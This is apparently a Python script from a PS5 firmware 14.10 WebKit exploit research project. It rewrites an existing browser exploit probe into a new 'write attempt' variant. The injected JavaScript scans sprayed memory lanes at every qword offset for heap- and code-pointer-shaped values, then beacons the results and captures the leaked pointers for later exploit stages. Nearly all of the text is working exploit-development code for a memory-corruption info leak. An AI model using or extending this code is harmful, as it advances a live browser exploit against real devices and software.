import pathlib

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase13_webkit\p691-walk-forge-fixed.html')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\tools\browser_runner\p810_write_attempt.html')

t = SRC.read_bytes().decode('utf-16')
# normalize \r\n to \n so the templates match (also affects the JS in both)
t = t.replace('\r\n', '\n')

# 1. beacon tags -> p810
t = t.replace("'/beacon/", "'/beacon/p810-", 1000000)

# 2. REPLACE the hit-detect: 0x58 fixed-offset check -> FULL-SCAN field-shift
#    detector across every lane, every qword offset 0x00..0xB8, beaconing the
#    offsets where pointer-shaped values appear (0x1000_0000_0000+ heap or
#    0x8xxxxxxx code segment).
OLD = """  /* Step 1: hit detection + leak L1/L2 */
  for(var i=0;i<window.__sp.length;i++){
    var a=le(window.__sp[i],0x58),c=le(window.__sp[i],0x68);
    if(a>0x1000000000n){bufs.push([window.__sp[i],c]);cands.push([window.__sp[i],c]);bufl1.push(a);if(!rawL)rawL=[a,c];}
  }
  if(rawL){L1=rawL[0];L2=rawL[1];}
  b('L1-'+hex(L1));b('L2-'+hex(L2));
  if(!bufs.length||L2===0n){b('NOLEAK');verd('bad','NOLEAK');return;}"""
NEW = """    if(RT>0){RTT=setTimeout(function(){location.href=location.href.replace(/([?&])rt=\\d+/,'$1rt='+(RT-1));},30000);}

  /* p810v4 Step 1 FIELD-SHIFT SCAN:
     14.23 hit-detect blind to +0x58 offset? Scan EVERY qword-aligned
     offset 0x00..0xB8 of every lane for heap/code-pointer-shaped values,
     beacon the offset histogram per shape. Fixed-offset L1/L2 preserved
     as compat if anything shows. */
  var shapeHit = null;
  var offHits = {};
  for(var i=0;i<window.__sp.length;i++){
    var lane = window.__sp[i];
    for(var off=0x00; off<=0xB8; off+=8){
      var v = le(lane, off);
      if(v > 0x1000000000n){
        offHits[off] = (offHits[off] || 0) + 1;
        if(!shapeHit){ shapeHit = [i, off, v]; }
      }
    }
  }
  var hist = [];
  for(var o in offHits){ hist.push('0x'+Number(o).toString(16)+'x'+offHits[o]); }
  b('FSCAN-' + (hist.length ? hist.join(',') : 'EMPTY'));
  /* GL1: a beacon of any nonzero qwords found: */
  var ptrLanes = 0;
  for(var q1 in offHits){ ptrLanes += offHits[q1]; }
  b('PTRS-'+ptrLanes);
  /* legacy compat: fixed offsets */
  var a = 0n, c = 0n;
  if (shapeHit){ a = le(window.__sp[shapeHit[0]], 0x58); c = le(window.__sp[shapeHit[0]], 0x68); }
  var aL = a, cL = c;
  b('L1-'+hex(aL)); b('L2-'+hex(cL));
  /* rebuild bufs on ANY nonzero pointer shape (field-shift-tolerant hit) */
  bufs = [];
  if (shapeHit){
    for(var i4=0; i4<window.__sp.length; i4++){
      var l4 = window.__sp[i4];
      for(var o4 = 0x00; o4 <= 0xB8; o4 += 8){
        var v4 = le(l4, o4);
        if (v4 > 0x1000000000n){
          bufs.push([l4, v4]);
          bufl1.push(v4);
          if (!rawL) rawL = [v4, v4];
          break;
        }
      }
    }
  }
  if (bufs.length){ L1 = bufs[0][1]; L2 = bufs[0][1]; }
  if(!bufs.length||L2===0n){b('NOLEAK');verd('bad','NOLEAK (v4 field-shift scan)');return;}"""

assert OLD in t, 'hit-detect block not found (exact match failed)'
t = t.replace(OLD, NEW)

OUT.write_text(t, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes)')
print('FSCAN block injected:', 'FSCAN-' in t)
